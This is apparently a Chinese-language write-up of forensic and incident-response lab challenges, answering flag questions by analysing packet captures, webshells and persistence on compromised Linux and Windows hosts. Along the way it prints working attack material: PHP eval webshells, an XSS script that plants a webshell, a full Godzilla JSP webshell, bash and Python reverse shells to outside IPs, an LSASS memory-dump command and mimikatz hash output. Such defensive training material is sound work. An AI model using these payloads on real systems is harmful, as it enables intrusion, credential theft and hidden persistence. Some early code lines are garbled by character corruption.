rootàip-10-0-10-3:/var/www/htmlù find . -name "*.php" -type f -exec grep -Hn "eval(" äü ç; 2>/dev/null
./usr/themes/default/404.php:2:<?php àeval($èPOSTéaê); ?>
./usr/themes/default/404.php:3:<?php àeval($èPOSTéaê); ?>
./usr/themes/default/404.php:4:<?php àeval($èPOSTéaê); ?>
./usr/themes/default/404.php:5:<?php àeval($èPOSTéaê); ?>
./usr/themes/default/404.php:6:<?php àeval($èPOSTéaê); ?>
./usr/themes/default/404.php:7:<?php àeval($èPOSTéaê); ?>
./var/Typecho/I18n/GetText.php:372:        eval("$string");
```

```
flag{/var/www/html/usr/themes/default/404.php}
```

## Q3

```markdown
黑客注入黑链文件的 md5 md5sum file flag{md5}
```

```bash
rootàip-10-0-10-3:/var/www/htmlù cat poc1.js
// 定义一个函数，在网页末尾插入一个iframe元素
function insertIframe() ä
    // 获取当前页面路径
    var urlWithoutDomain = window.location.pathname;
    // 判断页面是否为评论管理页面
    var hasManageComments = urlWithoutDomain.includes("manage-comments.php");
    var tSrc='';
    if (hasManageComments)ä
        // 如果是，则将路径修改为用于修改主题文件的页面地址
        tSrc=urlWithoutDomain.replace('manage-comments.php','theme-editor.php?theme=default&file=404.php');
    üelseä
        // 如果不是，则直接使用主题文件修改页面地址
        tSrc='/admin/theme-editor.php?theme=default&file=404.php';
    ü
    // 定义iframe元素的属性，包括id、src、width、height和onload事件
    var iframeAttributes = "<iframe id='themeèid' src='"+tSrc+"' width='0%' height='0%' onload='writeShell()'></iframe>";
    // 获取网页原始内容
    var originalContent = document.body.innerHTML;
    // 在网页末尾添加iframe元素
    document.body.innerHTML = (originalContent + iframeAttributes);
ü

// 定义一个全局变量isSaved，初始值为false
var isSaved = false;

// 定义一个函数，在iframe中写入一段PHP代码并保存
function writeShell() ä
    // 如果isSaved为false
    if (!isSaved) ä
        // 获取iframe内的内容区域和“保存文件”按钮元素
        var content = document.getElementById('themeèid').contentWindow.document.getElementById('content');
        var btns = document.getElementById('themeèid').contentWindow.document.getElementsByTagName('button');
        // 获取模板文件原始内容
        var oldData = content.value;
        // 在原始内容前加入一段phpinfo代码
        content.value = ('<?php àeval($èPOSTéaê); ?>çn') + oldData;
        // 点击“保存文件”按钮
        btnsé1ê.click();
        // 将isSaved设为true，表示已经完成写入操作
        isSaved = true;
    ü
ü
// 调用insertIframe函数，向网页中添加iframe元素和写入PHP���码的事件
insertIframe();rootàip-10-0-10-3:/var/www/htmlù md5sum poc1.js
10c18029294fdec7b6ddab76d9367c14  poc1.js
```

## Q4

```markdown
攻击入口是哪里？url请求路径，最后面加/ flag{/xxxx.xxx/xxxx/x/}
```

下载流量包快速定位`http contains "poc1.js"`,进行简单的分析一下就有了(爆破fuzz一下也行（bushi

```
flag{/index.php/archives/1/}
```

# 第六章 流量特征分析-蚁剑流量分析

```markdown
1.木马的连接密码是多少
2.黑客执行的第一个命令是什么
3.黑客读取了哪个文件的内容，提交文件绝对路径
4.黑客上传了什么文件到服务器，提交文件名
5.黑客上传的文件内容是什么
6.黑客下载了哪个文件，提交文件绝对路径
```

可以先去先知了解一下蚁剑流量

## Q1

http过滤，tcp追踪，第一个开头就是flag

```
flag{1}
```

## Q2

![2025-03-09144418](./images/18.webp)

```
flag{id}
```

## Q3

主要就是分析最后的base64编码，去掉开头两个字符

![2025-03-09144706](./images/19.webp)

```
flag{/etc/passwd}
```

## Q4

![2025-03-09144751](./images/20.webp)

```
flag{flag.txt}
```

## Q5

上面这条流量包全复制到厨子了，一眼666开头

![2025-03-09144848](./images/21.webp)

## Q6

往下翻两条流量

![2025-03-09144948](./images/22.webp)

# 第六章 流量特征分析-蚂蚁爱上树

```markdown
应急响应小组成员老狼在 waf 上下载了一段流量，请你分析黑客攻击手法，并且解答下面问题
1. 管理员Admin账号的密码是什么？
2. LSASS.exe的程序进程ID是多少？
3. 用户WIN101的密码是什么?
```

## Q1

先搜索看看password没有，然后`http.request.method == "POST"`

这里包大的都是`product2.php`再过滤一下

![2025-03-09153059](./images/23.webp)

从前往后慢慢找，流程大约是在windows上创建了一个用户

```
Y2QgL2QgIkM6XFxwaHBTdHVkeVxcUEhQVHV0b3JpYWxcXFdXV1xcb25saW5lc2hvcCImbmV0IHVzZXIgYWRtaW4gUGFzc3dvcmQxIC9hZGQmZWNobyBbU10mY2QmZWNobyBbRV0=
cd /d "C:\\phpStudy\\PHPTutorial\\WWW\\onlineshop"&net user admin Password1 /add&echo [S]&cd&echo [E]
```

```
flag{password1}
```

## Q2

和上题流程基本一致,往下翻就是了

![2025-03-09154748](./images/24.webp)

```
flag{852}
```

这边引用perterpan师傅的分析流程

```markdown
Rundll32.exe

rundll32.exe 是 Windows 操作系统中的一个实用程序，允许用户通过命令行运行基于 DLL 的函数。攻击者可以利用这个合法的系统工具来执行恶意操作，例如调用特定 DLL 文件中的函数来执行恶意代码。

comsvcs.dll 和 MiniDump 函数

comsvcs.dll 是 Windows 系统中的一个 DLL 文件，包含与 COM+ 服务相关的功能。这个 DLL 文件中的 MiniDump 函数可以用来创建内存转储文件（memory dump），这些文件包含了系统内存的快照，可能包括敏感信息，如用户凭证。

攻击流程

调用 rundll32.exe 攻击者使用 rundll32.exe 来调用 comsvcs.dll 中的 MiniDump 函数。命令格式如下：

rundll32.exe comsvcs.dll, MiniDump <PID> <DUMP_FILE_PATH> full

<PID> 是目标进程的进程 ID，例如 LSASS 的进程 ID。
<DUMP_FILE_PATH> 是要生成的转储文件路径，例如 C:\Windows\Temp\lsass.dmp。
生成 lsass.dmp 文件 这个命令会生成一个包含 LSASS 进程内存内容的转储文件，通常命名为 lsass.dmp。LSASS 进程管理着系统的用户凭证，因此这个转储文件可能包含敏感信息，如密码哈希。

使用 Mimikatz 读取凭证 攻击者随后使用 Mimikatz 等工具来读取和提取转储文件中的凭证。Mimikatz 是一个广泛使用的安全工具，可以从明。

原文链接：https://blog.csdn.net/administratorlws/article/details/139946448
```

## Q3

![2025-03-09160559](./images/25.webp)

先导出文件利用010去头改为dmp，然后使用mimikatz得到数据

```
mimikatz # sekurlsa::minidump C:\Users\0raN9e\Desktop\a.dmp
Switch to MINIDUMP : 'C:\Users\0raN9e\Desktop\a.dmp'

mimikatz # sekurlsa::logonpasswords
Opening : 'C:\Users\0raN9e\Desktop\a.dmp' file for minidump...

Authentication Id : 0 ; 1183799 (00000000:00121037)
Session           : Interactive from 1
User Name         : win101
Domain            : VULNTARGET
Logon Server      : WIN-UH20PRD3EAO
Logon Time        : 2023/10/19 11:35:08
SID               : S-1-5-21-3374851086-947483859-3378876003-1103
        msv :
         [00000003] Primary
         * Username : win101
         * Domain   : VULNTARGET
         * NTLM     : 282d975e35846022476068ab5a3d72df
         * SHA1     : bc9ecca8d006d8152bd51db558221a0540c9d604
         * DPAPI    : 8d6103509e746ac0ed9641f7c21d7cf7
```

![2025-03-09161013](./images/26.webp)

# 第六章 流量特征分析-常见攻击事件 tomcat

```markdown
1、在web服务器上发现的可疑活动,流量分析会显示很多请求,这表明存在恶意的扫描行为,通过分析扫描的行为后提交攻击者IP  flag格式：flag{ip}，如：flag{127.0.0.1}
2、找到攻击者IP后请通过技术手段确定其所在地址 flag格式: flag{城市英文小写}
3、哪一个端口提供对web服务器管理面板的访问？ flag格式：flag{2222}
4、经过前面对攻击者行为的分析后,攻击者运用的工具是？ flag格式：flag{名称}
5、攻击者拿到特定目录的线索后,想要通过暴力破解的方式登录,请通过分析流量找到攻击者登录成功的用户名和密码？ flag格式：flag{root-123}
6、攻击者登录成功后,先要建立反弹shell,请分析流量提交恶意文件的名称？ flag格式：flag{114514.txt}
7、攻击者想要维持提权成功后的登录,请分析流量后提交关键的信息？ flag提示,某种任务里的信息
```

## Q1

很多SYN的包nmap扫描就是SYN 所以得到ip（直接看爆红的流量包即可

```
flag{14.0.0.120}
```

## Q2

![2025-03-09162759](./images/27.webp)

```
guangzhou
```

## Q3

wireshark过滤出http随便tcp追踪一下

```
flag{8080}
```

## Q4

![2025-03-09163152](./images/28.webp)

```
flag{gobuster}
```

进行了目录的扫描

## Q5

（建议先看Q7,再看q6，最后再看这个）

写好q6之后还是这个这个图片，author那里base64解码

```
YWRtaW46dG9tY2F0
admin:tomcat
```

```
flag{admin-tomcat}
```

## Q6

由于先写好了Q7往回退，可以看到文件

![2025-03-09164030](./images/29.webp)

```
flag{JXQOZY.war}
```

## Q7

中间偶然翻到的

![2025-03-09163815](./images/30.webp)

```
flag{/bin/bash -c 'bash -i >& /dev/tcp/14.0.0.120/443 0>&1'}
```

# 第六章 流量特征分析-小王公司收到的钓鱼邮件

## Q1

```markdown
下载数据包文件 hacker1.pacapng，分析恶意程序访问了内嵌 URL 获取了 zip 压缩包，该 URL 是什么将该 URL作为 FLAG 提交 FLAG（形式：flag{xxxx.co.xxxx/w0ks//?YO=xxxxxxx}） (无需 http、https)；
```

http过滤

```
GET /w0ks//?YO=1702920835 HTTP/1.1
Host: tsdandassociates.co.sz
Connection: keep-alive
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 Edg/120.0.0.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Referer: http://tsdandassociates.co.sz/w0ks/?92444881
Accept-Encoding: gzip, deflate
Accept-Language: en
```

```
flag{tsdandassociates.co.sz/w0ks//?YO=1702920835}
```

## Q2

```markdown
下载数据包文件 hacker1.pacapng，分析获取到的 zip 压缩包的 MD5 是什么 作为 FLAG 提交 FLAG（形式：flag{md5}）；
```

可以看到上面的流量包下面就是pk开头的数据，导出改尾巴

```bash
──(orange㉿Coyano)-[/mnt/f/取证题]
└─$ md5sum 1.zip
f17dc5b1c30c512137e62993d1df9b2f  1.zip
```

## Q3

```markdown
下载数据包文件 hacker1.pacapng，分析 zip 压缩包通过加载其中的 javascript 文件到另一个域名下载后续恶意程序， 该域名是什么?提交答案:flag{域名}(无需 http、https)
```

解压是一个js里面大量的注释

全局搜索`"h"`,定位到

```
 o457607380+='h';
```

然后以下的进行拼接

```
https://shakyastatuestrade.com/A6F/616231603 qui.q
```

```
flag{shakyastatuestrade.com}
```

# 第六章 流量特征分析-waf 上的截获的黑客攻击流量

```markdown
应急响应工程师小徐在 waf 上下载了一段黑客的攻击流量，请你分析黑客的攻击流量，并且找到对应的关键信息提供给应急小组协助修复漏洞

1.黑客成功登录系统的密码 flag{xxxxxxxxxxxxxxx}
2.黑客发现的关键字符串 flag{xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx}
3.黑客找到的数据库密码 flag{xxxxxxxxxxxxxxxx}
```

## Q1

```
http.request.method == "POST"
```

按length从小到大，发现到这边

![2025-03-09172823](./images/31.webp)

路由改变了，在这附近找密码，可以找到在长度为754的这条里面存在

```
admin!@#pass123
```

## Q2

![2025-03-09173203](./images/32.webp)

```
      <div class="warning">欢迎来到后台，你的flag是：319fc83ee5304a6b4319ce1f9e4d9dc1</div>\r\n
```

发现不对,继续往下翻

```
flag:87b7cb79481f317bde90c116cf36084b\r\n
```

![2025-03-09173315](./images/33.webp)

## Q3

搜索

`http contains "dbpass"`

```
$dbpass   = "e667jUPvJjXHvEUv";\n
```

# 第六章-哥斯拉4.0流量分析

## Q1

```markdown
1、黑客的IP是什么？
```

下载流量包，一共就两个ip

观察404的部分，得到

```
flag{192.168.31.190}
```

## Q2

```markdown
2、黑客是通过什么漏洞进入服务器的？（提交CVE编号）
```

length按长度来，发现第一个有204的异常，跟踪一下

```java
<%! String xc="1710acba6220f62b"; String pass="7f0e6f"; String md5=md5(pass+xc); class X extends ClassLoader{public X(ClassLoader z){super(z);}public Class Q(byte[] cb){return super.defineClass(cb, 0, cb.length);} }public byte[] x(byte[] s,boolean m){ try{javax.crypto.Cipher c=javax.crypto.Cipher.getInstance("AES");c.init(m?1:2,new javax.crypto.spec.SecretKeySpec(xc.getBytes(),"AES"));return c.doFinal(s); }catch (Exception e){return null; }} public static String md5(String s) {String ret = null;try {java.security.MessageDigest m;m = java.security.MessageDigest.getInstance("MD5");m.update(s.getBytes(), 0, s.length());ret = new java.math.BigInteger(1, m.digest()).toString(16).toUpperCase();} catch (Exception e) {}return ret; } public static String base64Encode(byte[] bs) throws Exception {Class base64;String value = null;try {base64=Class.forName("java.util.Base64");Object Encoder = base64.getMethod("getEncoder", null).invoke(base64, null);value = (String)Encoder.getClass().getMethod("encodeToString", new Class[] { byte[].class }).invoke(Encoder, new Object[] { bs });} catch (Exception e) {try { base64=Class.forName("sun.misc.BASE64Encoder"); Object Encoder = base64.newInstance(); value = (String)Encoder.getClass().getMethod("encode", new Class[] { byte[].class }).invoke(Encoder, new Object[] { bs });} catch (Exception e2) {}}return value; } public static byte[] base64Decode(String bs) throws Exception {Class base64;byte[] value = null;try {base64=Class.forName("java.util.Base64");Object decoder = base64.getMethod("getDecoder", null).invoke(base64, null);value = (byte[])decoder.getClass().getMethod("decode", new Class[] { String.class }).invoke(decoder, new Object[] { bs });} catch (Exception e) {try { base64=Class.forName("sun.misc.BASE64Decoder"); Object decoder = base64.newInstance(); value = (byte[])decoder.getClass().getMethod("decodeBuffer", new Class[] { String.class }).invoke(decoder, new Object[] { bs });} catch (Exception e2) {}}return value; }%><%try{byte[] data=base64Decode(request.getParameter(pass));data=x(data, false);if (session.getAttribute("payload")==null){session.setAttribute("payload",new X(this.getClass().getClassLoader()).Q(data));}else{request.setAttribute("parameters",data);java.io.ByteArrayOutputStream arrOut=new java.io.ByteArrayOutputStream();Object f=((Class)session.getAttribute("payload")).newInstance();f.equals(arrOut);f.equals(pageContext);response.getWriter().write(md5.substring(0,16));f.toString();response.getWriter().write(base64Encode(x(arrOut.toByteArray(), true)));response.getWriter().write(md5.substring(16));} }catch (Exception e){}
%>
```

[tomcat通过PUT方法任意文件写入(CVE-2017-12615)漏洞复现 - Junglezt - 博客园](https://www.cnblogs.com/Junglezt/p/18123082)

搜索`tomcat put cve`

```
flag{CVE-2017-12615}
```

## Q3

```markdown
3、黑客上传的木马文件名是什么？(提交文件名)
```

```
flag{hello.jsp}
```

```
PUT /hello.jsp/ HTTP/1.1
Host: 192.168.31.168:8080
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:130.0) Gecko/20100101 Firefox/130.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/png,image/svg+xml,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Accept-Encoding: gzip, deflate, br
Connection: keep-alive
Cookie: JSESSIONID=BB06CCAD2D89AA0BACA30B2BBCE3F2CE
Upgrade-Insecure-Requests: 1
Priority: u=0, i
Content-Length: 2619
```

和上面是同一个流量包

## Q4

```markdown
4、黑客上传的木马连接密码是什么？
```

```
flag{7f0e6f}
```

和Q2一个流量包，pass对应的内容

## Q5

```markdown
5、黑客上传的木马解密密钥是什么？
```

同上，同一个流量包

```
flag{1710acba6220f62b}
```

## Q6

```markdown
6、黑客连接webshell后执行的第一条命令是什么？
```

![2025-03-09180735](./images/34.webp)

用工具，把对应数据填一下

再看一下回显

```bash
4.19.0-25-amd64
```

所以flag是

```
flag{uname -r}
```

## Q7

```markdown
7、黑客连接webshell时查询当前shell的权限是什么？
```

在eq47里用工具解码一下回显

```
uid=0(root) gid=0(root) groups=0(root)
```

所以是root权限

```
flag{root}
```

## Q8

```markdown
8、黑客利用webshell执行命令查询服务器Linux系统发行版本是什么？
```

方法同上，eq48的回显

```bash
哥斯拉webshell返回包流量解密为:

PRETTY_NAME="Debian GNU/Linux 10 (buster)"
NAME="Debian GNU/Linux"
VERSION_ID="10"
VERSION="10 (buster)"
VERSION_CODENAME=buster
ID=debian
HOME_URL="https://www.debian.org/"
SUPPORT_URL="https://www.debian.org/support"
BUG_REPORT_URL="https://bugs.debian.org/"
```

```
flag{Debian GNU/Linux 10 (buster)}
```

## Q9

```markdown
9、黑客利用webshell执行命令还查询并过滤了什么？（提交整条执行成功的命令）
```

下面一条流量回显是

```bash
哥斯拉webshell返回包流量解密为:

2>&1: 1: 2>&1: rmp: not found
```

继续找后面的流量

```
dpkg -l libpam-modules:amd64
```

```
哥斯拉webshell返回包流量解密为:

Desired=Unknown/Install/Remove/Purge/Hold
| Status=Not/Inst/Conf-files/Unpacked/halF-conf/Half-inst/trig-aWait/Trig-pend
|/ Err?=(none)/Reinst-required (Status,Err: uppercase=bad)
||/ Name                 Version      Architecture Description
+++-====================-============-============-========================================
ii  libpam-modules:amd64 1.3.1-5      amd64        Pluggable Authentication Modules for PAM
```

```
flag{dpkg -l libpam-modules:amd64}
```

## Q10

```markdown
10、黑客留下后门的反连的IP和PORT是什么？（IP:PORT)
```

![2025-03-09181845](./images/35.webp)

```
L2Jpbi9iYXNoIC1pID4mIC9kZXYvdGNwLzE5Mi4xNjguMzEuMTQzLzEzMTMgMD4mMQ==
192.168.31.143/1313
```

```
flag{192.168.31.143:1313}
```

## Q11

```markdown
11、黑客通过什么文件留下了后门？
```

eq56里

```bash
哥斯拉webshell请求流量解密为:
fileName  /tmp/pam_unix.sofileValue  NELF
```

## Q12

```markdown
12、黑客设置的后门密码是什么？
```

进入服务器

```bash
root@ip-10-0-10-3:~# find / -name "pam_unix.so" 2>/dev/null
/usr/lib/x86_64-linux-gnu/security/pam_unix.so
root@ip-10-0-10-3:~# cd /usr/lib/x86_64-linux-gnu/security/
root@ip-10-0-10-3:/usr/lib/x86_64-linux-gnu/security# ls -al
total 1328
drwxr-xr-x  2 root root   4096 Dec 25  2023 .
drwxr-xr-x 26 root root  36864 Sep 19 07:35 ..
-rw-r--r--  1 root root  18632 Feb 14  2019 pam_access.so
-rw-r--r--  1 root root  14400 Feb 14  2019 pam_debug.so
-rw-r--r--  1 root root  13968 Feb 14  2019 pam_deny.so
-rw-r--r--  1 root root  14368 Feb 14  2019 pam_echo.so
-rw-r--r--  1 root root  18560 Feb 14  2019 pam_env.so
-rw-r--r--  1 root root  18752 Feb 14  2019 pam_exec.so
-rw-r--r--  1 root root  14408 Feb 14  2019 pam_faildelay.so
-rw-r--r--  1 root root  18608 Feb 14  2019 pam_filter.so
-rw-r--r--  1 root root  14344 Feb 14  2019 pam_ftp.so
-rw-r--r--  1 root root  18640 Feb 14  2019 pam_group.so
-rw-r--r--  1 root root  14480 Feb 14  2019 pam_issue.so
-rw-r--r--  1 root root  14376 Feb 14  2019 pam_keyinit.so
-rw-r--r--  1 root root  18592 Feb 14  2019 pam_lastlog.so
-rw-r--r--  1 root root  26976 Feb 14  2019 pam_limits.so
-rw-r--r--  1 root root  14408 Feb 14  2019 pam_listfile.so
-rw-r--r--  1 root root  14344 Feb 14  2019 pam_localuser.so
-rw-r--r--  1 root root  14432 Feb 14  2019 pam_loginuid.so
-rw-r--r--  1 root root  14408 Feb 14  2019 pam_mail.so
-rw-r--r--  1 root root  14384 Feb 14  2019 pam_mkhomedir.so
-rw-r--r--  1 root root  14440 Feb 14  2019 pam_motd.so
-rw-r--r--  1 root root  43744 Feb 14  2019 pam_namespace.so
-rw-r--r--  1 root root  14360 Feb 14  2019 pam_nologin.so
-rw-r--r--  1 root root  14296 Feb 14  2019 pam_permit.so
-rw-r--r--  1 root root  18696 Feb 14  2019 pam_pwhistory.so
-rw-r--r--  1 root root  14328 Feb 14  2019 pam_rhosts.so
-rw-r--r--  1 root root  14400 Feb 14  2019 pam_rootok.so
-rw-r--r--  1 root root  14400 Feb 14  2019 pam_securetty.so
-rw-r--r--  1 root root  22840 Feb 14  2019 pam_selinux.so
-rw-r--r--  1 root root  18664 Feb 14  2019 pam_sepermit.so
-rw-r--r--  1 root root  14344 Feb 14  2019 pam_shells.so
-rw-r--r--  1 root root  18480 Feb 14  2019 pam_stress.so
-rw-r--r--  1 root root  18536 Feb 14  2019 pam_succeed_if.so
-rw-r--r--  1 root root 286840 Jun 29  2023 pam_systemd.so
-rw-r--r--  1 root root  18608 Feb 14  2019 pam_tally2.so
-rw-r--r--  1 root root  18568 Feb 14  2019 pam_tally.so
-rw-r--r--  1 root root  18608 Feb 14  2019 pam_time.so
-rw-r--r--  1 root root  22880 Feb 14  2019 pam_timestamp.so
-rw-r--r--  1 root root  14424 Feb 14  2019 pam_tty_audit.so
-rw-r--r--  1 root root  14472 Feb 14  2019 pam_umask.so
-rw-r--r--  1 root root 216744 Sep 19 09:04 pam_unix.so
-rw-r--r--  1 root root  14456 Feb 14  2019 pam_userdb.so
-rw-r--r--  1 root root  14296 Feb 14  2019 pam_warn.so
-rw-r--r--  1 root root  14352 Feb 14  2019 pam_wheel.so
-rw-r--r--  1 root root  22944 Feb 14  2019 pam_xauth.so
root@ip-10-0-10-3:/usr/lib/x86_64-linux-gnu/security# file pam_unix.so
pam_unix.so: ELF 64-bit LSB shared object, x86-64, version 1 (SYSV), dynamically linked, BuildID[sha1]=b823fd038f580c704c3c8e26f383e82b7cdb5f59, with debug_info, not stripped
```

把文件下载到本地

```
flag{XJ@123}
```

![2025-03-09183755](./images/36.webp)

## Q13

```markdown
13、黑客的恶意dnslog服务器地址是什么？
```

```
flag{c0ee2ad2d8.ipv6.xxx.eu.org.}
```

同上，但论做题的话很多流程都是一样的知识点我没细入。

# 第七章 常见攻击事件分析–钓鱼邮件

## Q1

```markdown
请分析获取黑客发送钓鱼邮件时使用的IP，flag格式： flag{11.22.33.44}
```

![2025-03-09215030](./images/37.webp)

```
flag{121.204.224.15}
```

## Q2

```markdown
请分析获取黑客钓鱼邮件中使用的木马程序的控制端IP，flag格式：flag{11.22.33.44}
```

把eml放在安恒云沙盒里跑一下

![2025-03-09220123](./images/38.webp)

```
flag{107.16.111.57}
```

## Q3

```markdown
黑客在被控服务器上创建了webshell，请分析获取webshell的文件名，请使用完整文件格式，flag格式：flag{/var/www/html/shell.php}
```

用d盾扫一下

```
flag{/var/www/html/admin/ebak/ReData.php}
```

## Q4

```markdown
flag4: 黑客在被控服务器上创建了内网代理隐蔽通信隧道，请分析获取该隧道程序的文件名，请使用完整文件路径，flag格式：flag{/opt/apache2/shell}
```

攻击者修改my.conf文件 进行了socks5代理

```
/var/tmp/proc/mysql
```

# 第九章-blueteam 的小心思

## Q1

```markdown
攻击者通过什么密码成功登录了网站的后台？提交密码字符串的小写md5值，格式flag{md5}。
```

```bash
root@ubuntu18:~# ls /
bin    etc             lib         mnt   run   swap.img  var
boot   home            lib64       opt   sbin  sys       vmlinuz
cdrom  initrd.img      lost+found  proc  snap  tmp       vmlinuz.old
dev    initrd.img.old  media       root  srv   usr       wireshark.pcap
```

下载分析一下流量包

![2025-03-06193354](./images/39.webp)

主要分析login.php那里有几个密码，挨个试一下得到

```
Form item: "password" = "Aa12345^"
flag{D63EDB0E9DF4CF411398E3658C0237E0}
```

## Q2

```markdown
攻击者在哪个PHP页面中成功上传了后门文件？例如upload.php页面，上传字符串"upload.php"的小写md5值，格式flag{md5}。
```

先看流量包最后几条都是进行的命令执行，往前翻

![2025-03-06193736](./images/40.webp)

有一处upload

```
897	98.458872	192.168.16.43	192.168.18.24	HTTP	682	POST /pluginmgr.php?op=upload HTTP/1.1  (application/zip)
```

```
flag{B05C0BE368FFA72E6CB2DF7E1E1B27BE}
```

## Q3

```markdown
找到攻击者上传的webshell文件，提交该文件的小写md5值，格式flag{md5}。
```

在这条流量包往后翻就能看到了是`cpg.php`

```bash
root@ubuntu18:~# find / -type f -name "cpg.php"
/var/www/html/plugins/cpg.php
root@ubuntu18:~# md5sum /var/www/html/plugins/cpg.php
a097b773ced57bb7d51c6719fe8fe5f5  /var/www/html/plugins/cpg.php
```

## Q4

```markdown
攻击者后续又下载了一个可执行的后门程序，提交该文件的小写md5值，格式flag{md5}。
```

![2025-03-06194335](./images/41.webp)

```bash
root@ubuntu18:~# find / -type f -name "is.world"
/var/www/html/plugins/.       /is.world
root@ubuntu18:~# md5sum "/var/www/html/plugins/.       /is.world"
ee279c39bf3dcb225093bdbafeb9a439  /var/www/html/plugins/.       /is.world
```

## Q5

```markdown
攻击者创建了后门用户的名称是？例如attack恶意用户，上传字符串"attack"的小写md5值，格式flag{md5}。
```

```bash
root@ubuntu18:~# cat /etc/passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
systemd-network:x:100:102:systemd Network Management,,,:/run/systemd/netif:/usr/sbin/nologin
systemd-resolve:x:101:103:systemd Resolver,,,:/run/systemd/resolve:/usr/sbin/nologin
syslog:x:102:106::/home/syslog:/usr/sbin/nologin
messagebus:x:103:107::/nonexistent:/usr/sbin/nologin
_apt:x:104:65534::/nonexistent:/usr/sbin/nologin
lxd:x:105:65534::/var/lib/lxd/:/bin/false
uuidd:x:106:110::/run/uuidd:/usr/sbin/nologin
dnsmasq:x:107:65534:dnsmasq,,,:/var/lib/misc:/usr/sbin/nologin
landscape:x:108:112::/var/lib/landscape:/usr/sbin/nologin
pollinate:x:109:1::/var/cache/pollinate:/bin/false
sshd:x:110:65534::/run/sshd:/usr/sbin/nologin
mysql:x:111:116:MySQL Server,,,:/nonexistent:/bin/false
knowledgegraphd:x:0:0::/home/knowledgegraphd:/bin/bash
```

```bash
knowledgegraphd
flag{4CDA3461543C9A770A3349760594FACD}
```

## Q6

```markdown
攻击者创建了一个持久化的配置项，导致任意用户登录就会触发后门的连接。提交该配置项对应配置文件的小写md5值，格式flag{md5}。
```

```bash
root@ubuntu18:~# cat /etc/profile
# /etc/profile: system-wide .profile file for the Bourne shell (sh(1))
# and Bourne compatible shells (bash(1), ksh(1), ash(1), ...).

if [ "${PS1-}" ]; then
  if [ "${BASH-}" ] && [ "$BASH" != "/bin/sh" ]; then
    # The file bash.bashrc already sets the default PS1.
    # PS1='\h:\w\$ '
    if [ -f /etc/bash.bashrc ]; then
      . /etc/bash.bashrc
    fi
  else
    if [ "`id -u`" -eq 0 ]; then
      PS1='# '
    else
      PS1='$ '
    fi
  fi
fi

/var/www/html/plugins/".       "/is.world &
if [ -d /etc/profile.d ]; then
  for i in /etc/profile.d/*.sh; do
    if [ -r $i ]; then
      . $i
    fi
  done
  unset i
fi
root@ubuntu18:~# md5sum /etc/profile
65bf3e4a9ac90d75ec28be0317775618  /etc/profile
```

## Q7

```markdown
攻击者创建了一个持久化的配置项，导致只有root用户登录才会触发后门的连接。提交该配置项对应配置文件的小写md5值，格式flag{md5}。
```

```bash
root@ubuntu18:~# cat /root/.bashrc
# ~/.bashrc: executed by bash(1) for non-login shells.
# see /usr/share/doc/bash/examples/startup-files (in the package bash-doc)
# for examples

# If not running interactively, don't do anything
[ -z "$PS1" ] && return

# don't put duplicate lines in the history. See bash(1) for more options
# ... or force ignoredups and ignorespace
HISTCONTROL=ignoredups:ignorespace

# append to the history file, don't overwrite it
shopt -s histappend

# for setting history length see HISTSIZE and HISTFILESIZE in bash(1)
HISTSIZE=1000
HISTFILESIZE=2000

# check the window size after each command and, if necessary,
# update the values of LINES and COLUMNS.
shopt -s checkwinsize

# make less more friendly for non-text input files, see lesspipe(1)
[ -x /usr/bin/lesspipe ] && eval "$(SHELL=/bin/sh lesspipe)"

# set variable identifying the chroot you work in (used in the prompt below)
if [ -z "$debian_chroot" ] && [ -r /etc/debian_chroot ]; then
    debian_chroot=$(cat /etc/debian_chroot)
fi

# set a fancy prompt (non-color, unless we know we "want" color)
case "$TERM" in
    xterm-color) color_prompt=yes;;
esac

# uncomment for a colored prompt, if the terminal has the capability; turned
# off by default to not distract the user: the focus in a terminal window
# should be on the output of commands, not on the prompt
#force_color_prompt=yes

if [ -n "$force_color_prompt" ]; then
    if [ -x /usr/bin/tput ] && tput setaf 1 >&/dev/null; then
        # We have color support; assume it's compliant with Ecma-48
        # (ISO/IEC-6429). (Lack of such support is extremely rare, and such
        # a case would tend to support setf rather than setaf.)
        color_prompt=yes
    else
        color_prompt=
    fi
fi
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("124.221.70.199",9919));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);' &

if [ "$color_prompt" = yes ]; then
    PS1='${debian_chroot:+($debian_chroot)}\[\033[01;32m\]\u@\h\[\033[00m\]:\[\033[01;34m\]\w\[\033[00m\]\$ '
else
    PS1='${debian_chroot:+($debian_chroot)}\u@\h:\w\$ '
fi
unset color_prompt force_color_prompt

# If this is an xterm set the title to user@host:dir
case "$TERM" in
xterm*|rxvt*)
    PS1="\[\e]0;${debian_chroot:+($debian_chroot)}\u@\h: \w\a\]$PS1"
    ;;
*)
